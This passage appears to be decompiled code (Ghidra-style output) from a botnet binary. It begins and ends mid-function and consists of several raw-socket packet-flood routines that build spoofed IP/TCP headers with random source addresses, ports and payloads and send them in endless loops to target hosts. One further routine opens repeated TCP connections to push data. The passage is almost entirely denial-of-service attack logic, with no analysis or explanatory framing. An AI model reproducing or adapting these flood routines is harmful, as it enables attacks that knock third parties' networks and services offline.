                  puVar15[2] = 0;
                  puVar15[3] = 0;
                }
              }
            }
          }
          iVar10 = iVar10 + 1;
          puVar15 = puVar15 + 6;
        } while (iVar10 != iVar12);
        local_3b4 = local_3b4 + 1;
        if (199 < local_3b4) {
          iVar10 = 0;
          puVar15 = puVar6;
          do {
            iVar10 = iVar10 + 1;
            if (-1 < (int)*puVar15) {
              FUN_0004ce30();
            }
            FUN_0004b1e0(puVar15[2]);
            *puVar15 = 0xffffffff;
            puVar15[5] = 1;
            puVar15[1] = 0;
            puVar15[2] = 0;
            puVar15[3] = 0;
            puVar15[4] = 0;
            puVar15 = puVar15 + 6;
          } while (iVar10 != iVar12);
          local_3b4 = 0;
        }
      } while( true );
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000110f0 @ 000110f0
// ---------------------------------------------------------

void FUN_000110f0(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  int iVar8;
  int iVar9;
  uint uVar10;
  undefined4 uVar11;
  int extraout_r1;
  int iVar12;
  uint uVar13;
  undefined1 *puVar14;
  int iVar15;
  undefined1 local_2b4;
  undefined1 local_2b3;
  ushort local_2b2;
  ushort local_2b0;
  ushort local_2ae;
  undefined1 local_2ac;
  undefined1 local_2ab;
  undefined2 local_2aa;
  int local_2a8;
  undefined4 local_2a4;
  undefined4 local_2a0;
  undefined4 uStack_29c;
  undefined4 uStack_298;
  undefined4 uStack_294;
  undefined4 local_290;
  undefined4 uStack_28c;
  undefined4 uStack_288;
  undefined4 uStack_284;
  undefined4 local_280;
  undefined4 uStack_27c;
  ushort local_278;
  ushort local_276;
  undefined4 uStack_274;
  undefined4 uStack_270;
  byte local_26c;
  byte local_26b;
  ushort local_26a;
  undefined2 local_268;
  undefined1 local_264 [512];
  undefined4 local_64;
  undefined4 uStack_60;
  undefined4 uStack_5c;
  undefined4 uStack_58;
  undefined4 local_54;
  undefined4 uStack_50;
  undefined4 uStack_4c;
  undefined4 uStack_48;
  undefined4 local_44;
  undefined4 uStack_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c [2];
  
  uVar1 = FUN_0000b7d0(param_3,param_4,4,0x40);
  uVar2 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar4 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar5 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  iVar6 = FUN_0000b764(param_3,param_4,0x19,*DAT_00011648);
  uVar7 = FUN_0000b7d0(param_3,param_4,0,0);
  if (param_2 != 0 && param_1 != 0) {
    uVar13 = 0;
    if ((-1 < (int)uVar7) && (uVar13 = uVar7, 0x1ff < (int)uVar7)) {
      uVar13 = 0x200;
    }
    iVar8 = FUN_00049ebc(2,3,6);
    if (-1 < iVar8) {
      local_2c[0] = 1;
      iVar9 = FUN_00049e74(iVar8,0,3,local_2c,4);
      if (-1 < iVar9) {
        FUN_00047be0(&local_64,1,0x28);
        uVar7 = FUN_00033818();
        iVar9 = 0;
        do {
          uVar10 = FUN_00033818();
          uVar10 = uVar10 + (int)((ulonglong)(uVar10 >> 2) * (ulonglong)DAT_0001164c >> 0x20) *
                            -0x1c & 0xfffffffc;
          *(undefined1 *)((int)&local_64 + uVar10) = 0x44;
          *(undefined1 *)((int)&local_64 + uVar10 + 1) = 10;
          uVar3 = FUN_00033818();
          *(undefined1 *)((int)&local_64 + uVar10 + 2) = uVar3;
          uVar3 = FUN_00033818();
          *(undefined1 *)((int)&local_64 + uVar10 + 3) = uVar3;
          uVar3 = FUN_00033818();
          *(undefined1 *)((int)&uStack_60 + uVar10) = uVar3;
          uVar3 = FUN_00033818();
          *(undefined1 *)((int)&uStack_60 + uVar10 + 1) = uVar3;
          uVar3 = FUN_00033818();
          iVar9 = iVar9 + 1;
          *(undefined1 *)((int)&uStack_5c + uVar10 + 1) = 0;
          *(undefined1 *)((int)&uStack_60 + uVar10 + 2) = uVar3;
          *(undefined1 *)((int)&uStack_60 + uVar10 + 3) = 0;
          *(undefined1 *)((int)&uStack_5c + uVar10) = 0;
        } while (iVar9 < (int)((uVar7 & 1) + 1));
        do {
          uVar11 = FUN_00033818();
          while( true ) {
            uVar7 = uVar4;
            if (0xfffd < uVar4 * 0x10000 - 0x10000 >> 0x10) {
              uVar7 = FUN_00033818();
              uVar7 = uVar7 % 0xfffe + 1;
            }
            uVar10 = uVar5;
            if (0xfffd < uVar5 * 0x10000 - 0x10000 >> 0x10) {
              uVar10 = FUN_00033818();
              uVar10 = uVar10 % 0xfffe + 1;
            }
            FUN_0003e380(uVar11,param_1);
            iVar9 = extraout_r1 * 0x18 + param_2;
            if (0xfffffffd < *(int *)(iVar9 + 0x10) - 1U) break;
            if ((iVar6 == 0) || (iVar15 = iVar6, iVar6 == *DAT_00011648)) {
              iVar15 = FUN_00033818();
            }
            FUN_00047be0(&local_2b4,0,0x250);
            local_2a0 = local_64;
            uStack_29c = uStack_60;
            uStack_298 = uStack_5c;
            uStack_294 = uStack_58;
            local_290 = local_54;
            uStack_28c = uStack_50;
            uStack_288 = uStack_4c;
            uStack_284 = uStack_48;
            local_280 = local_44;
            uStack_27c = uStack_40;
            iVar12 = uVar13 * 0x10000 + 0x500000;
            local_2b2 = (ushort)((uint)iVar12 >> 8) | (ushort)(byte)((uint)iVar12 >> 0x18);
            local_2b4 = 0x4f;
            local_2b3 = uVar2;
            iVar12 = FUN_00033818();
            local_2b0 = (ushort)((uint)(iVar12 << 0x10) >> 8) | (ushort)(byte)((uint)iVar12 >> 8);
            local_2ae = FUN_00033818();
            local_2ab = 6;
            local_2ae = local_2ae & 1;
            if (local_2ae != 0) {
              local_2ae = 0x20;
            }
            local_2a4 = *(undefined4 *)(iVar9 + 0x10);
            local_2ac = uVar1;
            local_2a8 = iVar15;
            local_2aa = FUN_0001621c(&local_2b4,0x3c);
            local_278 = (ushort)(uVar10 >> 8) & 0xff | (ushort)((uVar10 & 0xff) << 8);
            local_276 = (ushort)(uVar7 >> 8) & 0xff | (ushort)((uVar7 & 0xff) << 8);
            uStack_274 = FUN_00033818();
            local_26c = local_26c & 0x5f | 0x50;
            local_26b = local_26b | 2;
            uStack_270 = 0;
            uVar7 = FUN_00033818();
            iVar15 = ((uVar7 & 0xffff1fff) + 0x400) * 0x10000;
            uVar7 = ((uVar13 & 0xffff) + 0x14) * 0x10000;
            local_26a = (ushort)((uint)iVar15 >> 8) | (ushort)(byte)((uint)iVar15 >> 0x18);
            local_268 = 0;
            local_268 = FUN_0001626c(&local_2b4,&local_278,uVar7 >> 8 & 0xff00 | uVar7 >> 0x18,
                                     uVar13 + 0x14);
            if (uVar13 != 0) {
              iVar15 = 0;
              puVar14 = &local_2b4;
              do {
                uVar3 = FUN_00033818();
                iVar15 = iVar15 + 1;
                puVar14[0x50] = uVar3;
                puVar14 = puVar14 + 1;
              } while (iVar15 < (int)uVar13);
            }
            local_34 = 0;
            local_30 = 0;
            local_38 = *(undefined4 *)(iVar9 + 0x10);
            local_3c = CONCAT22(local_276,2);
            FUN_00049dec(iVar8,&local_2b4,uVar13 + 0x50,0,&local_3c,0x10);
            uVar11 = FUN_00033818();
          }
        } while( true );
      }
      FUN_0004ce30(iVar8);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00011650 @ 00011650
// ---------------------------------------------------------

void FUN_00011650(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  uint uVar8;
  int *piVar9;
  int iVar10;
  int extraout_r1;
  uint uVar11;
  int iVar12;
  undefined1 uStack_405d;
  undefined1 local_405c;
  undefined1 local_405b;
  undefined1 local_405a;
  undefined1 local_4059;
  byte local_4058;
  undefined1 local_4057;
  undefined1 local_4056;
  undefined1 local_4055;
  undefined1 auStack_4054 [16384];
  undefined2 local_54;
  ushort uStack_52;
  int local_50;
  undefined4 local_4c;
  undefined4 local_48;
  int local_44;
  undefined2 local_40;
  undefined2 local_3e;
  undefined1 local_3a;
  undefined1 local_39;
  undefined1 local_38;
  undefined1 local_37;
  undefined1 local_36;
  undefined1 local_35;
  undefined4 local_34;
  int local_30;
  undefined1 local_2c;
  undefined1 local_2b;
  undefined1 local_2a;
  undefined1 local_29;
  
  uVar5 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  if (param_2 == 0 || param_1 == 0) {
    return;
  }
  do {
    do {
      do {
        uVar6 = FUN_00033818();
        FUN_0003e380(uVar6,param_1);
        iVar12 = *(int *)(extraout_r1 * 0x18 + param_2 + 0x10);
      } while (0xfffffffd < iVar12 - 1U);
      local_30 = 0;
      local_34 = 4;
      uVar11 = uVar5 & 0xffff;
      if (0xfffd < ((uVar5 & 0xffff) - 1 & 0xffff)) {
        uVar11 = 0x50;
      }
      iVar7 = FUN_00049ebc(2,1,0);
    } while (iVar7 < 0);
    uVar8 = FUN_00041168(iVar7,3,0);
    FUN_00041168(iVar7,4,uVar8 | 0x800);
    local_48 = 0;
    local_4c = 0;
    _local_54 = CONCAT22((ushort)(uVar11 >> 8) | (ushort)((uVar11 & 0xff) << 8),2);
    local_50 = iVar12;
    iVar12 = FUN_00049970(iVar7,&local_54,0x10);
    if ((-1 < iVar12) || (piVar9 = (int *)FUN_00042ab8(), *piVar9 == 0x73)) {
      local_40 = 4;
      local_3e = 0;
      local_44 = iVar7;
      iVar12 = FUN_00041968(&local_44,1,400);
      if ((0 < iVar12) &&
         (((iVar12 = FUN_00049a28(iVar7,1,4,&local_30,&local_34), iVar12 == 0 && (local_30 == 0)) &&
          (iVar12 = FUN_00049d30(iVar7,DAT_00011a68,0x18,0x4000), -1 < iVar12)))) {
        local_405a = 4;
        local_405c = 0;
        local_405b = 0;
        local_4059 = 0;
        local_4058 = 0;
        local_4057 = 0;
        local_4056 = 0;
        local_4055 = 0;
        FUN_00049d30(iVar7,&uStack_405d,9,0x4000);
        local_39 = 3;
        local_35 = 0xff;
        local_3a = 0;
        local_38 = 0;
        local_37 = 0;
        local_36 = 0xff;
        local_405a = 4;
        local_4055 = 0;
        local_405c = 0;
        local_405b = 6;
        local_4059 = 0;
        local_4058 = 0;
        local_4057 = 0;
        local_4056 = 0;
        thunk_FUN_0003cfdc(auStack_4054,&local_3a,6);
        FUN_00049d30(iVar7,&uStack_405d,0xf,0x4000);
        iVar12 = 1;
        while( true ) {
          bVar1 = (byte)((uint)iVar12 >> 0x18) & 0x7f;
          local_405a = 1;
          local_405c = 0;
          local_405b = 3;
          local_4059 = 4;
          uVar2 = (undefined1)((uint)iVar12 >> 0x10);
          uVar3 = (undefined1)((uint)iVar12 >> 8);
          uVar4 = (undefined1)iVar12;
          local_4058 = bVar1;
          local_4057 = uVar2;
          local_4056 = uVar3;
          local_4055 = uVar4;
          thunk_FUN_0003cfdc(auStack_4054,DAT_00011a6c,3);
          iVar10 = FUN_00049d30(iVar7,&uStack_405d,0xc,0x4000);
          iVar12 = iVar12 + 2;
          if (iVar10 < 0) break;
          local_29 = 8;
          local_405a = 3;
          local_4059 = 0;
          local_2c = 0;
          local_2b = 0;
          local_2a = 0;
          local_405c = 0;
          local_405b = 4;
          local_4058 = bVar1;
          local_4057 = uVar2;
          local_4056 = uVar3;
          local_4055 = uVar4;
          thunk_FUN_0003cfdc(auStack_4054,&local_2c,4);
          iVar10 = FUN_00049d30(iVar7,&uStack_405d,0xd,0x4000);
          if ((iVar10 < 0) || (iVar12 == 0x191)) break;
        }
      }
    }
    FUN_0004ce30(iVar7);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00011a70 @ 00011a70
// ---------------------------------------------------------

void FUN_00011a70(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  ushort uVar3;
  undefined2 uVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  undefined4 *puVar9;
  undefined4 *extraout_r1;
  uint uVar10;
  int iVar11;
  undefined4 uVar12;
  int iVar13;
  int iVar14;
  ushort local_44;
  int local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  uVar2 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar5 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar3 = FUN_0000b7d0(param_3,param_4,0,0x200);
  cVar1 = FUN_0000b7d0(param_3,param_4,1,1);
  if (param_1 != 0) {
    if (uVar3 == 0) {
      uVar3 = 1;
    }
    else if (0x578 < uVar3) {
      uVar3 = 0x578;
    }
    iVar6 = FUN_0004aa7c(param_1,4);
    iVar7 = FUN_0004aa7c(param_1,4);
    if (iVar7 != 0 && iVar6 != 0) {
      iVar11 = 0;
      if (param_1 != 0) {
        do {
          *(undefined4 *)(iVar7 + iVar11 * 4) = 0xffffffff;
          iVar11 = iVar11 + 1;
        } while (iVar11 != param_1);
      }
      iVar11 = uVar5 * 0x10000;
      uVar10 = uVar5 & 0xffff;
      if (iVar11 != -0x10000) {
        uVar10 = uVar5 & 0xff;
      }
      local_2c = 0;
      local_38 = 0;
      local_34 = 0;
      local_30 = 0;
      if (iVar11 != -0x10000) {
        local_44 = (ushort)(byte)((uint)iVar11 >> 0x18) | (ushort)(uVar10 << 8);
      }
      else {
        local_44 = FUN_00033818();
      }
      if (param_1 != 0) {
        iVar11 = 0;
        iVar14 = 0;
        local_3c = 0;
        do {
          iVar8 = FUN_0004aa7c(1,0x5dc);
          puVar9 = (undefined4 *)0xffff;
          *(int *)(local_3c + iVar6) = iVar8;
          if (iVar8 == 0) {
LAB_00011c98:
            iVar11 = 0;
            iVar14 = 0;
            do {
              iVar14 = iVar14 + 1;
              if (-1 < *(int *)(iVar11 + iVar7)) {
                FUN_0004ce30(*(int *)(iVar11 + iVar7),puVar9);
              }
              FUN_0004b1e0(*(undefined4 *)(iVar11 + iVar6));
              iVar11 = iVar11 + 4;
              puVar9 = extraout_r1;
            } while (iVar14 != param_1);
            goto LAB_00011cc4;
          }
          if (uVar2 == 0xffff) {
            uVar4 = FUN_00033818();
            *(undefined2 *)(param_2 + iVar14 + 2) = uVar4;
          }
          else {
            *(ushort *)(param_2 + iVar14 + 2) = uVar2 >> 8 | uVar2 << 8;
          }
          iVar13 = param_2 + iVar14;
          iVar8 = FUN_00049ebc(2,2,0);
          iVar11 = iVar11 + 1;
          iVar14 = iVar14 + 0x18;
          puVar9 = &local_38;
          *(int *)(local_3c + iVar7) = iVar8;
          if (iVar8 == -1) goto LAB_00011c98;
          local_34 = 0;
          local_38 = CONCAT22(local_44,2);
          FUN_000498e8(iVar8,puVar9,0x10);
          if (*(byte *)(iVar13 + 0x14) < 0x20) {
            uVar10 = *(uint *)(iVar13 + 0x10);
            uVar5 = FUN_00033818();
            uVar5 = (uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 |
                    uVar10 << 0x18) + (uVar5 >> *(sbyte *)(iVar13 + 0x14));
            *(uint *)(iVar13 + 4) =
                 uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 * 0x1000000
            ;
          }
          FUN_00049970(*(undefined4 *)(local_3c + iVar7),iVar13,0x10);
          local_3c = local_3c + 4;
        } while (iVar11 != param_1);
      }
      if (cVar1 != '\0') {
        do {
          for (iVar11 = 0; iVar11 < param_1; iVar11 = iVar11 + 1) {
            uVar12 = *(undefined4 *)(iVar6 + iVar11 * 4);
            FUN_00033a48(uVar12,uVar3);
            FUN_00049d30(*(undefined4 *)(iVar7 + iVar11 * 4),uVar12,uVar3,0x4000);
          }
        } while( true );
      }
      iVar11 = 0;
      do {
        for (; iVar11 < param_1; iVar11 = iVar11 + 1) {
          FUN_00049d30(*(undefined4 *)(iVar7 + iVar11 * 4),*(undefined4 *)(iVar6 + iVar11 * 4),uVar3
                       ,0x4000);
        }
        iVar11 = 0;
      } while( true );
    }
LAB_00011cc4:
    FUN_0004b1e0(iVar6);
    FUN_0004b1e0(iVar7);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00011dc4 @ 00011dc4
// ---------------------------------------------------------

void FUN_00011dc4(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  int iVar14;
  int *piVar15;
  int iVar16;
  int iVar17;
  uint uVar18;
  int iVar19;
  undefined4 uVar20;
  uint uVar21;
  int iVar22;
  byte *pbVar23;
  int local_158;
  undefined1 auStack_150 [20];
  ushort local_13c;
  undefined2 local_13a;
  uint local_138;
  uint local_134;
  byte local_12f;
  undefined1 auStack_50 [4];
  uint local_4c;
  undefined2 local_40;
  ushort local_3e;
  uint local_3c;
  undefined4 local_30;
  uint local_2c [2];
  
  iVar14 = FUN_0004aa7c(param_1,0x10);
  piVar15 = (int *)FUN_0004aa7c(param_1,4);
  bVar1 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar11 = FUN_0000b7d0(param_3,param_4,3,0xffff);
  bVar2 = FUN_0000b7d0(param_3,param_4,4,0x40);
  cVar3 = FUN_0000b7d0(param_3,param_4,5,1);
  uVar12 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  bVar4 = FUN_0000b7d0(param_3,param_4,0xb,0);
  bVar5 = FUN_0000b7d0(param_3,param_4,0xc,1);
  bVar6 = FUN_0000b7d0(param_3,param_4,0xd,1);
  bVar7 = FUN_0000b7d0(param_3,param_4,0xe,0);
  bVar8 = FUN_0000b7d0(param_3,param_4,0xf,0);
  bVar9 = FUN_0000b7d0(param_3,param_4,0x10,0);
  local_158 = FUN_0000b7d0(param_3,param_4,0,0x300);
  if (local_158 < 1) {
    local_158 = 1;
  }
  else if (0x578 < local_158) {
    local_158 = 0x578;
  }
  cVar10 = FUN_0000b7d0(param_3,param_4,1,1);
  uVar18 = (uint)(piVar15 == (int *)0x0 || iVar14 == 0);
  if (piVar15 != (int *)0x0 && iVar14 != 0) {
    iVar16 = FUN_00049ebc(2,3,6);
    if (iVar16 != -1) {
      local_2c[0] = 1;
      iVar17 = FUN_00049e74(iVar16,uVar18,3,local_2c,4);
      if (iVar17 != -1) {
        local_2c[0] = uVar18;
        if (param_1 != 0) {
          do {
            while (iVar17 = FUN_00049ebc(2,1,0), iVar17 != -1) {
              uVar18 = FUN_00041168(iVar17,3,0);
              FUN_00041168(iVar17,4,uVar18 | 0x800);
              local_40 = 2;
              iVar22 = local_2c[0] * 0x18 + param_2;
              if (*(byte *)(iVar22 + 0x14) < 0x20) {
                uVar21 = *(uint *)(iVar22 + 0x10);
                uVar18 = FUN_00033818();
                uVar18 = (uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                         uVar21 << 0x18) +
                         (uVar18 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
                local_3c = uVar18 >> 0x18 | (uVar18 & 0xff0000) >> 8 | (uVar18 & 0xff00) << 8 |
                           uVar18 * 0x1000000;
              }
              else {
                local_3c = *(uint *)(iVar22 + 0x10);
              }
              if (uVar12 == 0xffff) {
                local_3e = FUN_00033818();
              }
              else {
                local_3e = uVar12 >> 8 | uVar12 << 8;
              }
              FUN_00049970(iVar17,&local_40,0x10);
              iVar22 = FUN_000420dc(0);
              do {
                local_30 = 0x10;
                iVar19 = FUN_00049bac(iVar16,auStack_150,0x100,0x4000,auStack_50,&local_30);
                uVar18 = local_2c[0];
                if (iVar19 == -1) {
                  return;
                }
                if ((0x28 < iVar19 && local_4c == local_3c) && (local_13c == local_3e)) {
                  if ((local_12f & 0x12) == 0x12) {
                    iVar17 = local_2c[0] * 0x10 + iVar14;
                    *(ushort *)(iVar17 + 0xe) = local_13c;
                    *(uint *)(iVar17 + 4) =
                         local_138 >> 0x18 | (local_138 & 0xff0000) >> 8 | (local_138 & 0xff00) << 8
                         | local_138 << 0x18;
                    *(uint *)(iVar17 + 8) =
                         local_134 >> 0x18 | (local_134 & 0xff0000) >> 8 | (local_134 & 0xff00) << 8
                         | local_134 << 0x18;
                    *(undefined2 *)(iVar17 + 0xc) = local_13a;
                    *(uint *)(iVar14 + local_2c[0] * 0x10) = local_3c;
                    iVar17 = FUN_0004a144(local_158 + 0x28);
                    piVar15[uVar18] = iVar17;
                    pbVar23 = (byte *)piVar15[local_2c[0]];
                    *pbVar23 = *pbVar23 & 0x4f | 0x40;
                    iVar17 = (local_158 + 0x28) * 0x10000;
                    *pbVar23 = *pbVar23 & 0xf5 | 5;
                    *(ushort *)(pbVar23 + 4) = uVar11 >> 8 | uVar11 << 8;
                    pbVar23[1] = bVar1;
                    *(ushort *)(pbVar23 + 2) =
                         (ushort)((uint)iVar17 >> 8) | (ushort)(byte)((uint)iVar17 >> 0x18);
                    if (cVar3 != '\0') {
                      pbVar23[6] = 0x40;
                      pbVar23[7] = 0;
                    }
                    pbVar23[8] = bVar2;
                    pbVar23[9] = 6;
                    *(undefined4 *)(pbVar23 + 0xc) = *DAT_000125b4;
                    iVar17 = local_2c[0] * 0x10 + iVar14;
                    *(undefined4 *)(pbVar23 + 0x10) = *(undefined4 *)(iVar14 + local_2c[0] * 0x10);
                    uVar20 = *(undefined4 *)(iVar17 + 8);
                    *(undefined2 *)(pbVar23 + 0x14) = *(undefined2 *)(iVar17 + 0xc);
                    *(undefined4 *)(pbVar23 + 0x18) = uVar20;
                    uVar20 = *(undefined4 *)(iVar17 + 4);
                    *(undefined2 *)(pbVar23 + 0x16) = *(undefined2 *)(iVar17 + 0xe);
                    *(undefined4 *)(pbVar23 + 0x1c) = uVar20;
                    pbVar23[0x20] = pbVar23[0x20] & 0x5f | 0x50;
                    pbVar23[0x21] = pbVar23[0x21] | 0x10;
                    uVar13 = FUN_00033818();
                    pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
                    pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
                    pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
                    pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
                    pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
                    pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
                    *(undefined2 *)(pbVar23 + 0x22) = uVar13;
                    FUN_00033a48(pbVar23 + 0x28,local_158);
                    goto LAB_00012400;
                  }
                  if ((local_12f & 5) != 0) break;
                }
                iVar19 = FUN_000420dc();
              } while (iVar19 - iVar22 < 0xb);
              FUN_0004ce30(iVar17);
            }
LAB_00012400:
            local_2c[0] = local_2c[0] + 1;
          } while ((int)local_2c[0] < param_1);
        }
        uVar18 = local_158 * 0x10000 + 0x140000;
        do {
          do {
            local_2c[0] = 0;
          } while (param_1 == 0);
          iVar17 = *piVar15;
          while( true ) {
            if (uVar11 == 0xffff) {
              uVar13 = FUN_00033818();
              *(undefined2 *)(iVar17 + 4) = uVar13;
            }
            if (cVar10 != '\0') {
              FUN_00033a48(iVar17 + 0x28,local_158);
            }
            *(undefined2 *)(iVar17 + 10) = 0;
            uVar13 = FUN_0001621c(iVar17,0x14);
            iVar22 = local_2c[0] * 0x10 + iVar14;
            uVar21 = *(uint *)(iVar22 + 4);
            *(uint *)(iVar22 + 4) = uVar21 + 1;
            *(uint *)(iVar17 + 0x18) =
                 uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 | uVar21 << 0x18
            ;
            uVar21 = *(uint *)(iVar22 + 8);
            *(undefined2 *)(iVar17 + 10) = uVar13;
            *(uint *)(iVar17 + 0x1c) =
                 uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 | uVar21 << 0x18
            ;
            *(undefined2 *)(iVar17 + 0x24) = 0;
            uVar13 = FUN_0001626c(iVar17,iVar17 + 0x14,uVar18 * 0x100 >> 0x10 | uVar18 >> 0x18,
                                  local_158 + 0x14);
            *(undefined2 *)(iVar17 + 0x24) = uVar13;
            iVar22 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar22 + 2) = *(undefined2 *)(iVar17 + 0x16);
            FUN_00049dec(iVar16,iVar17,local_158 + 0x28,0x4000,iVar22,0x10);
            local_2c[0] = local_2c[0] + 1;
            if (param_1 <= (int)local_2c[0]) break;
            iVar17 = piVar15[local_2c[0]];
          }
        } while( true );
      }
      FUN_0004ce30(iVar16);
    }
  }
  else {
    FUN_0004b1e0(iVar14);
    FUN_0004b1e0(piVar15);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000125b8 @ 000125b8
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void FUN_000125b8(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  undefined2 uVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  undefined4 uVar21;
  uint uVar22;
  byte extraout_r3;
  byte bVar23;
  uint uVar24;
  byte *pbVar25;
  int iVar26;
  int local_88;
  int local_40;
  int local_2c [2];
  
  iVar12 = FUN_0004aa7c(param_1,4);
  bVar1 = FUN_0000b7d0(param_3,param_4,2,0);
  uVar13 = FUN_0000b7d0(param_3,param_4,3,0xffff);
  bVar2 = FUN_0000b7d0(param_3,param_4,4,0x40);
  cVar3 = FUN_0000b7d0(param_3,param_4,5,0);
  uVar14 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  uVar15 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar16 = FUN_0000b7d0(param_3,param_4,0x11,0xffff);
  iVar17 = FUN_0000b7d0(param_3,param_4,0x12,0xffff);
  bVar4 = FUN_0000b7d0(param_3,param_4,0xb,0);
  bVar5 = FUN_0000b7d0(param_3,param_4,0xc,1);
  bVar6 = FUN_0000b7d0(param_3,param_4,0xd,0);
  bVar7 = FUN_0000b7d0(param_3,param_4,0xe,0);
  bVar8 = FUN_0000b7d0(param_3,param_4,0xf,0);
  bVar9 = FUN_0000b7d0(param_3,param_4,0x10,0);
  local_40 = FUN_0000b7d0(param_3,param_4,0,0x200);
  if (local_40 < 1) {
    local_40 = 1;
  }
  else if (0x578 < local_40) {
    local_40 = 0x578;
  }
  cVar10 = FUN_0000b7d0(param_3,param_4,1,1);
  iVar18 = FUN_0000b764(param_3,param_4,0x19,*DAT_00012d00);
  if ((iVar12 != 0) && (iVar19 = FUN_00049ebc(2,3,6), iVar19 != -1)) {
    local_2c[0] = 1;
    iVar20 = FUN_00049e74(iVar19,0,3,local_2c,4);
    if (iVar20 != -1) {
      local_2c[0] = 0;
      if (param_1 == 0) {
        local_88 = local_40 << 0x10;
      }
      else {
        local_88 = local_40 * 0x10000;
        do {
          iVar20 = local_2c[0];
          uVar21 = FUN_0004aa7c(0x5e6,1);
          *(undefined4 *)(iVar12 + iVar20 * 4) = uVar21;
          pbVar25 = *(byte **)(iVar12 + local_2c[0] * 4);
          *pbVar25 = *pbVar25 & 0x4f | 0x40;
          *pbVar25 = *pbVar25 & 0xf5 | 5;
          pbVar25[1] = bVar1;
          pbVar25[8] = bVar2;
          pbVar25[9] = 6;
          *(int *)(pbVar25 + 0xc) = iVar18;
          uVar21 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          if (cVar3 != '\0') {
            pbVar25[6] = 0x40;
            pbVar25[7] = 0;
          }
          *(ushort *)(pbVar25 + 2) =
               (ushort)((uint)((local_88 + 0x280000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(local_88 + 0x280000) >> 0x18);
          *(ushort *)(pbVar25 + 4) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(undefined4 *)(pbVar25 + 0x10) = uVar21;
          *(ushort *)(pbVar25 + 0x14) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar25[0x20] = pbVar25[0x20] & 0x5f | 0x50;
          pbVar25[0x21] = pbVar25[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar25 + 0x18) =
               (uVar16 & 0xff0000) >> 8 | uVar16 >> 0x18 | (uVar16 & 0xff00) << 8 | uVar16 << 0x18;
          *(ushort *)(pbVar25 + 0x16) =
               (ushort)(((uVar15 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar15 >> 8);
          pbVar25[0x21] = pbVar25[0x21] & 0xef | (bVar5 & 1) << 4;
          pbVar25[0x21] = pbVar25[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar25[0x21] = pbVar25[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar25[0x21] = pbVar25[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar25[0x21] = bVar9 & 1 | pbVar25[0x21] & 0xfe;
          uVar11 = FUN_00033818();
          *(undefined2 *)(pbVar25 + 0x22) = uVar11;
          uVar11 = FUN_00033818();
          bVar23 = extraout_r3;
          if (bVar6 != 0) {
            bVar23 = pbVar25[0x21] | 8;
          }
          *(undefined2 *)(pbVar25 + 0x22) = uVar11;
          if (bVar6 != 0) {
